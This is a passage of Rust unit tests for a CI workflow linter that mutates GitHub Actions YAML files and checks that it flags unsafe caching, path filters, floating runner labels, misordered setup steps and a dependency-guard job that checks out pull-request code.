    fn a_security_cache_that_saves_on_a_pull_request_is_red() {
        let src = real(SECURITY_WORKFLOW);
        assert_eq!(security_cache_problems(&src), Vec::<String>::new());
        assert_eq!(
            src.matches(SAVE_OFF_PULL_REQUESTS).count(),
            2,
            "both jobs cache"
        );
        for (nth, id) in [(0, "changes"), (1, "deps-security")] {
            let line = format!("save-if: {SAVE_OFF_PULL_REQUESTS}");
            let at = src.match_indices(&line).nth(nth).unwrap().0;
            for to in ["save-if: true", "cache-on-failure: true"] {
                let mutated = format!("{}{to}{}", &src[..at], &src[at + line.len()..]);
                let p = security_cache_problems(&mutated);
                assert!(
                    p.iter()
                        .any(|m| m.contains(&format!("the {id} job's cache"))),
                    "{id} {to}: {p:?}"
                );
            }
        }
    }

    #[test]
    fn a_workflow_level_path_filter_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "    pull_request:\n",
            "    pull_request:\n        paths:\n            - app/**\n",
        );
        assert!(
            p.iter().any(|m| m.contains("workflow-level `paths:`")),
            "{p:?}"
        );
    }

    /// A path filter on a workflow a pull request or the merge queue runs can leave a required
    /// check pending, so it is red there: ci.yml, and dependency-guard.yml, whose job is no gate
    /// tier yet is a required check. A push-only workflow carries no required check, so this rule
    /// passes a filter there, until a pull request trigger joins it; cache-warm.yml's own rule
    /// refuses one there anyway (`warm_trigger_problems`).
    #[test]
    fn a_path_filter_is_red_only_where_a_pull_request_or_the_merge_queue_runs() {
        let has_paths = |p: &[String]| p.iter().any(|m| m.contains("workflow-level `paths"));
        let p = mutated(
            DEPENDENCY_GUARD_WORKFLOW,
            "    pull_request:\n",
            "    pull_request:\n        paths:\n            - Cargo.lock\n",
        );
        assert!(has_paths(&p), "dependency-guard: {p:?}");
        let warm = ci_job::CACHE_WARM_WORKFLOW;
        let filtered = real(warm).replacen(
            "            - main\n",
            "            - main\n        paths:\n            - Cargo.lock\n",
            1,
        );
        assert!(filtered.contains("        paths:\n"), "the anchor moved");
        let p = problems_of(warm, &filtered);
        assert!(!has_paths(&p), "push-only cache-warm: {p:?}");
        for event in ["pull_request", "pull_request_target", "merge_group"] {
            let src = filtered.replacen(
                "    workflow_dispatch:\n",
                &format!("    workflow_dispatch:\n    {event}:\n"),
                1,
            );
            assert!(has_paths(&problems_of(warm, &src)), "cache-warm on {event}");
        }
        let p = mutated(
            warm,
            "    workflow_dispatch:\n",
            "    workflow_dispatch:\n        paths-ignore: [docs/**]\n    pull_request:\n",
        );
        assert!(
            p.iter().any(|m| m.contains("workflow-level `paths-ignore")),
            "{p:?}"
        );
        // Triggers this cannot read may include a pull request, so the rule holds there too.
        let wf = parse("on: {push: {paths: [x]}, Bad!: 1}\njobs:\n").unwrap();
        assert!(events(&wf).is_err(), "the control must be unreadable");
        assert!(
            has_paths(&problems(warm, &wf)),
            "unreadable triggers passed"
        );
    }

    #[test]
    fn a_coverage_step_outside_the_entry_point_is_red() {
        let p = mutated(
            COVERAGE_WORKFLOW,
            "run: cargo xtask ci-job coverage",
            "run: cargo llvm-cov report",
        );
        assert!(
            p.iter().any(|m| m.contains("job `coverage` must run")),
            "{p:?}"
        );
    }

    #[test]
    fn a_security_scan_outside_the_entry_point_is_red() {
        let p = mutated(
            SECURITY_WORKFLOW,
            "run: cargo xtask ci-job deps-security",
            "run: osv-scanner scan source -r .",
        );
        assert!(
            p.iter().any(|m| m.contains("job `deps-security` must run")),
            "{p:?}"
        );
    }

    const GUARD_STEP: &str = "            - name: Refuse an unapproved dependency change\n";

    /// A pattern edited in the YAML alone is a second copy of the path rule.
    #[test]
    fn a_guard_script_with_its_own_pattern_is_red() {
        let p = mutated(DEPENDENCY_GUARD_WORKFLOW, "Cargo\\.lock|", "");
        assert!(
            p.iter()
                .any(|m| m.contains("job `dependency-guard`") && m.contains("pattern=")),
            "{p:?}"
        );
    }

    /// A checkout is what puts the pull request's code in reach of the job that judges it.
    #[test]
    fn a_guard_job_that_takes_an_action_or_a_second_script_is_red() {
        let checkout = format!(
            "            - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n\
             {GUARD_STEP}"
        );
        let p = mutated(DEPENDENCY_GUARD_WORKFLOW, GUARD_STEP, &checkout);
        assert!(p.iter().any(|m| m.contains("takes no action")), "{p:?}");
        let second = format!("            - run: ./configure\n{GUARD_STEP}");
        let p = mutated(DEPENDENCY_GUARD_WORKFLOW, GUARD_STEP, &second);
        assert!(
            p.iter().any(|m| m.contains("exactly one `run:` script")),
            "{p:?}"
        );
    }

    /// Calling the entry point would need the branch built on the runner.
    #[test]
    fn a_guard_job_is_not_asked_to_call_xtask() {
        let p = problems_of(DEPENDENCY_GUARD_WORKFLOW, &real(DEPENDENCY_GUARD_WORKFLOW));
        assert_eq!(p, Vec::<String>::new());
    }

    #[test]
    fn a_guard_job_on_the_wrong_runner_or_under_another_id_is_red() {
        let p = mutated(
            DEPENDENCY_GUARD_WORKFLOW,
            "runs-on: ubuntu-24.04",
            "runs-on: macos-26",
        );
        assert!(
            p.iter().any(|m| m.contains("must run on `ubuntu-*`")),
            "{p:?}"
        );
        let p = mutated(
            DEPENDENCY_GUARD_WORKFLOW,
            "\n    dependency-guard:\n",
            "\n    guard:\n",
        );
        assert!(p.iter().any(|m| m.contains("job `guard` has no")), "{p:?}");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-job dependency-guard` has no workflow job")),
            "{p:?}"
        );
    }

    #[test]
    fn a_frontend_unit_job_without_its_entry_point_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "run: cargo xtask ci-job frontend-unit",
            "run: pnpm --dir app test",
        );
        assert!(
            p.iter().any(|m| m.contains("job `frontend-unit` must run")),
            "{p:?}"
        );
    }

    #[test]
    fn the_language_servers_action_precedes_every_suite_entry_point() {
        for (file, job) in [(CI_WORKFLOW, "test"), (COVERAGE_WORKFLOW, "coverage")] {
            let wf = parse(&real(file)).unwrap();
            let j = wf.jobs.iter().find(|j| j.id == job).unwrap();
            let entry = format!("cargo xtask ci-job {job}");
            let at = |f: &dyn Fn(&Step) -> bool| j.steps.iter().position(f);
            let servers = at(&|s| s.uses.as_deref() == Some("./.github/actions/language-servers"))
                .unwrap_or_else(|| panic!("{file} {job}: no language-servers step"));
            let checks = at(&|s| s.run.as_deref() == Some(entry.as_str())).unwrap();
            assert!(servers < checks, "{file} {job}");
        }
    }

    #[test]
    fn setup_after_the_entry_point_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "              run: cargo xtask ci-job test\n",
            "              run: cargo xtask ci-job test\n\n            - name: Late servers\n              \
             uses: ./.github/actions/language-servers\n\n            - name: Install late\n              \
             run: echo hi\n",
        );
        for what in [
            "setup `./.github/actions/language-servers`",
            "setup `Install late`",
        ] {
            assert!(p.iter().any(|m| m.contains(what)), "{what}: {p:?}");
        }
    }

    #[test]
    fn a_job_whose_toolchain_omits_a_component_it_runs_is_red() {
        let p = mutated(CI_WORKFLOW, "                  components: clippy\n", "");
        assert!(
            p.iter()
                .any(|m| m.contains("job `tauri-suites` runs `clippy`")),
            "{p:?}"
        );
        let p = mutated(
            CI_WORKFLOW,
            "components: rustfmt, clippy",
            "components: clippy",
        );
        assert!(
            p.iter().any(|m| m.contains("job `lint` runs `rustfmt`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_job_on_the_wrong_runner_is_red() {
        // The macOS line as the workflow pins it now, so a new pin moves the
        // mutation with it rather than leaving it nothing to mutate.
        let src = real(CI_WORKFLOW);
        let pinned: Vec<&str> = src
            .lines()
            .filter(|l| l.trim_start().starts_with("runs-on: macos-"))
            .collect();
        assert_eq!(pinned.len(), 1, "one macOS job expected: {pinned:?}");
        let line = pinned[0];
        let p = mutated(
            CI_WORKFLOW,
            &format!("{line}\n"),
            &format!("{}\n", line.replacen("macos-", "ubuntu-", 1)),
        );
        assert!(
            p.iter()
                .any(|m| m.contains("`tauri-suites` must run on `macos-*`")),
            "{p:?}"
        );
    }

    /// Every workflow file, as (published path, text).
    fn every_workflow() -> Vec<(String, String)> {
        let root = crate::workspace_root().unwrap();
        action_pins::workflow_files(&root)
            .unwrap()
            .into_iter()
            .map(|p| {
                let file = p
                    .strip_prefix(&root)
                    .unwrap()
                    .to_string_lossy()
                    .replace('\\', "/");
                (file, std::fs::read_to_string(&p).unwrap())
            })
            .collect()
    }

    fn label_problems(file: &str, src: &str) -> Vec<String> {
        runner_label_problems(file, &parse(src).unwrap(), !action_pins::publishes(file))
    }

    /// Each label line of every workflow — a job's `runs-on:` or a matrix's `os:` entry — swapped
    /// in turn for each floating label, is red naming that job and that label. The real files
    /// carry none.
    #[test]
    fn a_floating_label_in_any_job_of_any_workflow_is_red() {
        let mut mutated_lines = 0;
        for (file, src) in every_workflow() {
            assert_eq!(label_problems(&file, &src), Vec::<String>::new(), "{file}");
            let lines: Vec<&str> = src.lines().collect();
            for (i, line) in lines.iter().enumerate() {
                let t = line.trim_start();
                let Some(key) = ["runs-on: ", "- os: "]
                    .into_iter()
                    .find(|k| t.starts_with(k) && !t.contains("${{"))
                else {
                    continue;
                };
                for floating in ["ubuntu-latest", "macos-latest", "windows-latest"] {
                    let indent = &line[..line.len() - t.len()];
                    let mut m = lines.clone();
                    let new = format!("{indent}{key}{floating}");
                    m[i] = &new;
                    let msrc = m.join("\n");
                    let wf = parse(&msrc).unwrap();
                    let job = wf
                        .jobs
                        .iter()
                        .find(|j| runner_labels(j).unwrap().iter().any(|l| l == floating))
                        .unwrap_or_else(|| panic!("{file}:{}: no job took the label", i + 1));
                    let p = label_problems(&file, &msrc);
                    assert!(
                        p.iter().any(|m| m.contains(&format!(
                            "job `{}` runs on `{floating}`, a floating label",
                            job.id
                        ))),
                        "{file}:{}: {p:?}",
                        i + 1
                    );
                    mutated_lines += 1;
                }
            }
        }
        // ci.yml's eight jobs, cache-warm's, release's matrices: a parser that found no label
        // lines would pass the loop above by testing nothing.
        assert!(
            mutated_lines >= 3 * 20,
            "only {mutated_lines} mutations ran"
        );
    }

    /// The whole check, not just the rule: the cache-warm workflow and a publishing workflow,
    /// which `problems` skips, are both read.
    #[test]
    fn a_floating_label_in_cache_warm_or_release_is_red_through_the_scan() {
        for (file, from, to, job) in [
            (
                ci_job::CACHE_WARM_WORKFLOW,
                "runs-on: ubuntu-24.04",
                "runs-on: ubuntu-latest",
                "cache-warm",
            ),
            (
                ci_job::RELEASE_WORKFLOW,
                "- os: windows-2025",
                "- os: windows-latest",
                "cli",
            ),
            (
                ci_job::RELEASE_WORKFLOW,
                "runs-on: ubuntu-24.04",
                "runs-on: ubuntu-latest",
                "publish-cli",
            ),
        ] {
            let src = real(file);
            assert!(src.contains(from), "{file}: anchor `{from}` absent");
            let d = tree_with(&[(file, &src.replacen(from, to, 1))]);
            for f in ["app/package.json", "app/tests/e2e-bins.ts"] {
                std::fs::create_dir_all(d.path().join(f).parent().unwrap()).unwrap();
                std::fs::copy(crate::workspace_root().unwrap().join(f), d.path().join(f)).unwrap();
            }
            let p = scan(d.path()).unwrap();
            assert!(
                p.iter().any(|m| m.starts_with(file)
                    && m.contains(&format!("job `{job}` runs on `"))
                    && m.contains("a floating label")),
                "{file}: {p:?}"
            );
        }
    }

    #[test]
    fn every_spelling_of_a_floating_label_is_red() {
        for runs_on in [
            "\"ubuntu-latest\"",
            "'ubuntu-latest' # pinned, honest",
            "ubuntu-latest # a comment",
            "Ubuntu-Latest",
            "[self-hosted, ubuntu-latest]",
        ] {
            let src = format!("on: push\njobs:\n    a:\n        runs-on: {runs_on}\n");
            let p = label_problems("f.yml", &src);
            assert!(
                p.iter()
                    .any(|m| m.contains("job `a` runs on `") && m.contains("floating label")),
                "{runs_on}: {p:?}"
            );
        }
        let matrix = "on: push\njobs:\n    a:\n        strategy:\n            matrix:\n                \
                      os: [ubuntu-24.04, macos-latest]\n        runs-on: ${{ matrix.os }}\n";
        let p = label_problems("f.yml", matrix);
        assert!(p.iter().any(|m| m.contains("`macos-latest`")), "{p:?}");
    }

    /// A label this check cannot resolve is red, never read as exact.
    #[test]
    fn a_runs_on_this_check_cannot_resolve_is_red() {
        let src = real(ci_job::RELEASE_WORKFLOW);
        let anchor = "runs-on: ${{ matrix.os }}";
        assert!(src.contains(anchor));
        for (to, needle) in [
            (
                "runs-on: ${{ fromJSON(inputs.runners) }}",
                "from an expression this check cannot resolve",
            ),
            (
                "runs-on: ${{ matrix.runner }}",
                "which its matrix never sets",
            ),
        ] {
            let p = label_problems(ci_job::RELEASE_WORKFLOW, &src.replacen(anchor, to, 1));
            assert!(
                p.iter()
                    .any(|m| m.contains("job `cli` builds `runs-on") && m.contains(needle)),
                "{to}: {p:?}"
            );
        }
        let block = "on: push\njobs:\n    a:\n        runs-on:\n            group: big\n";
        let p = label_problems("f.yml", block);
        assert!(p.iter().any(|m| m.contains("block `runs-on:`")), "{p:?}");
    }

    /// act maps one Linux label; a job on another one never runs on the image act was given.
    #[test]
    fn a_linux_label_act_does_not_map_is_red_where_act_reads() {
        let src = real(CI_WORKFLOW).replacen("runs-on: ubuntu-24.04", "runs-on: ubuntu-22.04", 1);
        let p = label_problems(CI_WORKFLOW, &src);
        assert!(
            p.iter()
                .any(|m| m.contains("job `changes` runs on `ubuntu-22.04`, but act maps only")),
            "{p:?}"
        );
        // A publishing workflow is not act's, so its Linux label is its own choice.
        let src = real(ci_job::RELEASE_WORKFLOW).replacen(
            "runs-on: ubuntu-24.04",
            "runs-on: ubuntu-22.04",
            1,
        );
        assert_eq!(
            label_problems(ci_job::RELEASE_WORKFLOW, &src),
            Vec::<String>::new()
        );
    }

    /// rust-cache's key holds the runner's OS and architecture, not its image.
    #[test]
    fn a_cache_warm_on_another_image_than_its_restorers_is_red() {
        let (ci, warm) = (real(CI_WORKFLOW), real(ci_job::CACHE_WARM_WORKFLOW));
        let full = real(ci_job::E2E_FULL_WORKFLOW);
        let sources = [
            (CI_WORKFLOW, ci.as_str()),
            (ci_job::E2E_FULL_WORKFLOW, full.as_str()),
        ];
        assert_eq!(cache_warm_problems(&sources, &warm), Vec::<String>::new());
        let warm = warm.replacen("runs-on: ubuntu-24.04", "runs-on: ubuntu-26.04", 1);
        let p = cache_warm_problems(&sources, &warm);
        for (file, id) in WARM_CACHE_JOBS {
            let short = file.rsplit('/').next().unwrap();
            assert!(
                p.iter()
                    .any(|m| m.contains(&format!("{short}'s {id} job runs on"))
                        && m.contains("the cache key does not hold the image")),
                "{id}: {p:?}"
            );
        }
    }

    #[test]
    fn a_local_action_that_checks_or_is_missing_is_red() {
        let ok = "runs:\n    using: composite\n    steps:\n        - run: npm i -g x\n";
        assert!(local_action_problems("f", "./a", Some(ok)).is_empty());
        let sneaky = format!("{ok}        - run: cargo xtask foundation\n");
        assert!(
            local_action_problems("f", "./a", Some(&sneaky))
                .iter()
                .any(|m| m.contains("calls xtask"))
        );
        assert!(!local_action_problems("f", "./a", Some("runs:\n    using: node20\n")).is_empty());
        assert!(
            local_action_problems("f", "./a", None)
                .iter()
                .any(|m| m.contains("names no"))
        );
    }

    #[test]
    fn parser_reads_block_and_inline_runs_and_needs_forms() {
        let wf = parse(
            "on:\n  push:\njobs:\n  a:\n    needs: [x, \"y\"]\n    steps:\n      - name: one\n        \
             run: |\n          echo hi\n\n          echo there\n      # comment\n      - uses: foo@v1\n        \
             with:\n          k: v\n      - run: 'inline'\n        working-directory: 'app'\n  b:\n    needs:\n      - a\n    if: ${{ x }}\n",
        )
        .unwrap();
        assert_eq!(wf.jobs.len(), 2);
        assert_eq!(wf.jobs[0].needs, ["x", "y"]);
        assert_eq!(wf.jobs[0].steps.len(), 3);
        assert_eq!(
            wf.jobs[0].steps[0].run.as_deref(),
            Some("echo hi\n\necho there")
        );
        assert_eq!(wf.jobs[0].steps[1].run, None);
        assert_eq!(wf.jobs[0].steps[2].run.as_deref(), Some("inline"));
        assert_eq!(
            wf.jobs[0].steps[2].working_directory.as_deref(),
            Some("app")
        );
        assert_eq!(wf.jobs[1].needs, ["a"]);
        assert_eq!(wf.jobs[1].if_expr.as_deref(), Some("${{ x }}"));
    }

    #[test]
    fn parser_refuses_what_it_does_not_understand() {
        assert!(parse("jobs:\n  a:\n    steps:\n      - run: x\n     bad: y\n").is_err());
        assert!(parse("jobs:\n\ta:\n").is_err());
    }
}
